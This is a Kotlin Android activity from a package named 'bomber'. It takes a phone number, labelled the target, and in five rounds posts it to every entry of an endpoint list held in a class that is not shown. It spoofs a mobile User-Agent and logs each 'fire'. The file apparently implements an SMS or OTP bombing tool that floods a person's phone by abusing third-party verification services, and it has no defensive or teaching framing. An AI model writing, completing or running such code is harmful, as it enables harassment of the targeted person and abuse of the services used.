package com.ak.bomber

import android.app.Activity
import android.os.Bundle
import android.widget.*
import java.net.HttpURLConnection
import java.net.URL

class MainActivity : Activity() {
    private lateinit var tvLog: TextView
    private var isRunning = false

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        val etNumber = findViewById<EditText>(R.id.etNumber)
        val btnStart = findViewById<Button>(R.id.btnStart)
        tvLog = findViewById(R.id.tvLog)

        btnStart.setOnClickListener {
            if (isRunning) return@setOnClickListener
            val target = etNumber.text.toString().trim()
            if (target.length < 10) {
                log("[-] Invalid number")
                return@setOnClickListener
            }
            isRunning = true
            btnStart.text = "STOP"
            tvLog.text = ""
            log("[+] Starting for $target\n")

            Thread {
                for (round in 1..5) {
                    if (!isRunning) break
                    uiLog(">> ROUND $round/5")
                    for (ep in EndpointStore.endpoints) {
                        if (!isRunning) break
                        fire(ep, target)
                        Thread.sleep(1500)
                    }
                }
                runOnUiThread {
                    log("\n[✓] COMPLETED")
                    isRunning = false
                    btnStart.text = "START"
                }
            }.start()
        }
    }

    private fun fire(ep: Endpoint, target: String) {
        try {
            val url = URL(ep.url)
            val conn = url.openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded")
            conn.setRequestProperty("User-Agent", "Mozilla/5.0 (Linux; Android 13)")
            conn.doOutput = true
            val postData = "${ep.field}=${target}"
            conn.outputStream.write(postData.toByteArray())
            val code = conn.responseCode
            if (code in 200..299) {
                uiLog("  [OK] ${ep.name}")
            } else {
                uiLog("  [$code] ${ep.name}")
            }
            conn.disconnect()
        } catch (e: Exception) {
            uiLog("  [X] ${ep.name} - ${e.message?.take(15)}")
        }
    }

    private fun uiLog(msg: String) {
        runOnUiThread { log(msg) }
    }

    private fun log(msg: String) {
        tvLog.append("$msg\n")
    }
}
